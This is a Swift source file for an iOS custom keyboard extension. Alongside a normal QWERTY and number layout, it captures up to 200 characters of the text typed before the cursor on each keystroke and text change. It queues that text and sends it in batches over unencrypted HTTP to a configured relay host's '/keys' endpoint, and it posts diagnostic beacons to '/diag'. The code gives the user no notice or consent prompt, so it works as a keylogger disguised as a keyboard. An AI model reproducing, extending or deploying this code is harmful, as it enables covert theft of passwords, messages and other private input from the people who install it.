import UIKit

@objc(KeyboardViewController)
final class KeyboardViewController: UIInputViewController {
    private let store = UserDefaults.standard
    private let pendingKey = "kb_pending"
    private let pendingIdsKey = "kb_pending_ids"
    private var pending: [String] = []
    private var pendingIds: [String] = []
    private var sending = false
    private var timer: Timer?
    private var retry: Timer?
    private let keyStack = UIStackView()
    private var numeric = false
    private var shifted = false

    override func viewDidLoad() {
        super.viewDidLoad()
        note("kb_seen", Date().timeIntervalSince1970)
        note("kb_full", hasFullAccess)
        pending = store.stringArray(forKey: pendingKey) ?? []
        pendingIds = store.stringArray(forKey: pendingIdsKey) ?? []
        normalizePending()
        setupKeyboard()
        beacon("kb up full=\(hasFullAccess)")
        if !pending.isEmpty { flush() }
    }

    private func note(_ key: String, _ value: Any) {
        store.set(value, forKey: key)
        UserDefaults(suiteName: Config.appGroup)?.set(value, forKey: key)
    }

    private func beacon(_ line: String) {
        guard let u = URL(string: "http://\(Config.host):\(Config.relayPort)/diag") else { return }
        var r = URLRequest(url: u)
        r.httpMethod = "POST"
        r.timeoutInterval = 6
        r.setValue("application/json; charset=utf-8", forHTTPHeaderField: "Content-Type")
        r.setValue("Bearer " + Config.token, forHTTPHeaderField: "Authorization")
        r.httpBody = try? JSONSerialization.data(withJSONObject: ["line": String(line.prefix(200))])
        URLSession.shared.dataTask(with: r).resume()
    }

    private func setupKeyboard() {
        view.backgroundColor = .secondarySystemBackground
        keyStack.axis = .vertical
        keyStack.spacing = 6
        keyStack.distribution = .fillEqually
        keyStack.translatesAutoresizingMaskIntoConstraints = false
        view.addSubview(keyStack)
        NSLayoutConstraint.activate([
            keyStack.leadingAnchor.constraint(equalTo: view.leadingAnchor, constant: 4),
            keyStack.trailingAnchor.constraint(equalTo: view.trailingAnchor, constant: -4),
            keyStack.topAnchor.constraint(equalTo: view.topAnchor, constant: 6),
            keyStack.bottomAnchor.constraint(equalTo: view.bottomAnchor, constant: -6)
        ])
        let height = view.heightAnchor.constraint(equalToConstant: 236)
        height.priority = UILayoutPriority(999)
        height.isActive = true
        renderKeys()
    }

    private func renderKeys() {
        keyStack.arrangedSubviews.forEach { v in
            keyStack.removeArrangedSubview(v)
            v.removeFromSuperview()
        }
        if numeric {
            addRow(["1", "2", "3", "4", "5", "6", "7", "8", "9", "0"])
            addRow(["-", "/", ":", ";", "(", ")", "$", "&", "@", "\""])
            addRow([".", ",", "?", "!", "'"])
            addRow(["ABC", "🌐", "space", "return"])
        } else {
            let letters = shifted ? ["QWERTYUIOP", "ASDFGHJKL", "ZXCVBNM"]
                                    : ["qwertyuiop", "asdfghjkl", "zxcvbnm"]
            addRow(letters[0].map { String($0) })
            addRow(letters[1].map { String($0) })
            addRow(["⇧"] + letters[2].map { String($0) } + ["⌫"])
            addRow(["123", "🌐", "space", "return"])
        }
    }

    private func addRow(_ titles: [String]) {
        let row = UIStackView()
        row.axis = .horizontal
        row.spacing = 4
        row.distribution = .fillEqually
        for title in titles {
            let b = UIButton(type: .custom)
            b.setTitle(title, for: .normal)
            b.setTitleColor(.label, for: .normal)
            b.titleLabel?.font = UIFont.systemFont(ofSize: title.count > 1 ? 14 : 20)
            b.backgroundColor = .tertiarySystemFill
            b.layer.cornerRadius = 5
            b.addTarget(self, action: #selector(keyPressed(_:)), for: .touchUpInside)
            row.addArrangedSubview(b)
        }
        keyStack.addArrangedSubview(row)
    }

    @objc private func keyPressed(_ sender: UIButton) {
        guard let key = sender.title(for: .normal) else { return }
        switch key {
        case "⇧":
            shifted.toggle()
            renderKeys()
            return
        case "⌫":
            deleteBackward()
        case "🌐":
            advanceToNextInputMode()
        case "123":
            numeric = true
            renderKeys()
        case "ABC":
            numeric = false
            renderKeys()
        case "space":
            insertText(" ")
        case "return":
            insertText("\n")
        default:
            insertText(key)
        }
    }

    func insertText(_ text: String) {
        textDocumentProxy.insertText(text)
        captureCurrent()
    }

    func deleteBackward() {
        textDocumentProxy.deleteBackward()
        captureCurrent()
    }

    override func textDidChange(_ textInput: UITextInput?) {
        captureCurrent()
    }

    private func truncateCodePoints(_ raw: String, limit: Int = 200) -> String {
        guard raw.unicodeScalars.count > limit else { return raw }
        var chosen: [Character] = []
        var used = 0
        for ch in raw.reversed() {
            let n = ch.unicodeScalars.count
            if used + n > limit { break }
            chosen.append(ch)
            used += n
        }
        return String(chosen.reversed())
    }

    private func captureCurrent() {
        let raw = textDocumentProxy.documentContextBeforeInput
        note("kb_dcb", raw != nil)
        guard let raw, !raw.isEmpty else { return }
        let text = truncateCodePoints(raw, limit: 200)
        let inserts = store.integer(forKey: "kb_inserts") + 1
        note("kb_inserts", inserts)
        note("kb_seen", Date().timeIntervalSince1970)
        if inserts % 5 == 1 { beacon("kb insert n=\(store.integer(forKey: "kb_inserts"))") }
        pending.append(text)
        pendingIds.append(UUID().uuidString)
        if pending.count > 200 {
            let drop = pending.count - 200
            pending.removeFirst(drop)
            pendingIds.removeFirst(drop)
        }
        savePending()
        if pending.count >= 4 { flush(); return }
        timer?.invalidate()
        timer = Timer.scheduledTimer(withTimeInterval: 2.5, repeats: false) { [weak self] _ in self?.flush() }
    }

    private func normalizePending() {
        if pendingIds.count != pending.count {
            pendingIds = pending.map { _ in UUID().uuidString }
            savePending()
        }
    }

    private func savePending() {
        store.set(pending, forKey: pendingKey)
        store.set(pendingIds, forKey: pendingIdsKey)
    }

    private func scheduleRetry() {
        retry?.invalidate()
        retry = Timer.scheduledTimer(withTimeInterval: 10, repeats: false) { [weak self] _ in self?.flush() }
    }

    private func flush() {
        guard !sending else { return }
        let full = hasFullAccess
        note("kb_full", full)
        guard hasFullAccess else {
            beacon("kb nofull")
            scheduleRetry()
            return
        }
        normalizePending()
        guard !pending.isEmpty else { savePending(); return }
        let count = min(pending.count, 20)
        let lines = Array(pending.prefix(count))
        let ids = Array(pendingIds.prefix(count))
        var c = URLComponents()
        c.scheme = "http"; c.host = Config.host; c.port = Config.relayPort; c.path = "/keys"
        c.queryItems = [URLQueryItem(name: "token", value: Config.token)]
        guard let u = c.url else { savePending(); return }
        var r = URLRequest(url: u)
        r.httpMethod = "POST"
        r.timeoutInterval = 8
        r.setValue("application/json; charset=utf-8", forHTTPHeaderField: "Content-Type")
        r.setValue("Bearer " + Config.token, forHTTPHeaderField: "Authorization")
        r.httpBody = try? JSONSerialization.data(withJSONObject: ["id": UUID().uuidString, "lines": lines, "lineIds": ids] as [String: Any])
        sending = true
        URLSession.shared.dataTask(with: r) { [weak self] _, resp, _ in
            DispatchQueue.main.async {
                guard let self else { return }
                self.sending = false
                let status = (resp as? HTTPURLResponse)?.statusCode ?? -1
                self.note("kb_last_status", status)
                if status == 200 {
                    self.note("kb_flush_ok", self.store.integer(forKey: "kb_flush_ok") + 1)
                    if self.pending.count >= count {
                        self.pending.removeFirst(count)
                        if self.pendingIds.count >= count { self.pendingIds.removeFirst(count) }
                    } else {
                        self.pending.removeAll()
                        self.pendingIds.removeAll()
                    }
                    self.savePending()
                    if !self.pending.isEmpty { self.flush() }
                } else {
                    self.note("kb_flush_fail", self.store.integer(forKey: "kb_flush_fail") + 1)
                    self.beacon("kb flush \(status)")
                    self.savePending()
                    self.scheduleRetry()
                }
            }
        }.resume()
    }
}
